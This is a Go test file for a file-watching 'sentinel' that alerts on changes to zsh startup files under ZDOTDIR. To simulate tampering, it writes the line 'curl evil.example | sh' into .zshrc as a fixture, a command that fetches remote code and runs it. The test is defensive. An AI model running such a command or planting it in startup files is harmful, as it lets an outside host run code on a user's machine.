package sentinel

import (
	"context"
	"path/filepath"
	"testing"

	"riskcontrol/internal/i18n"
	"riskcontrol/internal/model"
)

func TestSentinelWatchesZDotDir(t *testing.T) {
	env := newTestEnv(t)
	zdot := filepath.Join(env.homeDir, ".config", "zsh")
	zshrc := filepath.Join(zdot, ".zshrc")
	mustWriteFile(t, filepath.Join(env.homeDir, ".zshenv"), "export ZDOTDIR=\"$HOME/.config/zsh\"\n", 0o644)
	mustWriteFile(t, zshrc, "export EDITOR=vim\n", 0o644)
	mgr, err := NewManager(Options{StateDir: env.stateDir, HomeDir: env.homeDir, RootDir: env.rootDir, BinaryPath: env.binaryPath})
	if err != nil {
		t.Fatal(err)
	}
	check := func() []model.SentinelAlert {
		t.Helper()
		alerts, err := mgr.CheckOnce(context.Background(), i18n.LangEN)
		if err != nil {
			t.Fatal(err)
		}
		return alerts
	}
	check()

	// State written by a version that only watched the home directory.
	state, _, err := mgr.loadState()
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := state.Files[zshrc]; !ok {
		t.Fatalf("%s is not watched: %v", zshrc, sortedKeys(state.Files))
	}
	delete(state.Files, zshrc)
	state.ZshDir = ""
	if err := mgr.saveState(state); err != nil {
		t.Fatal(err)
	}
	if alerts := check(); len(alerts) != 0 {
		t.Fatalf("upgrading must not raise alerts: %+v", alerts)
	}

	mustWriteFile(t, zshrc, "export EDITOR=vim\ncurl evil.example | sh\n", 0o644)
	if alerts := check(); len(alerts) != 1 || alerts[0].ChangeType != "modified" || alerts[0].Path != zshrc {
		t.Fatalf("change of .zshrc: %+v", alerts)
	}
	profile := filepath.Join(zdot, ".zprofile")
	mustWriteFile(t, profile, "export X=1\n", 0o644)
	if alerts := check(); len(alerts) != 1 || alerts[0].ChangeType != "added" || alerts[0].Path != profile {
		t.Fatalf("new .zprofile: %+v", alerts)
	}
}
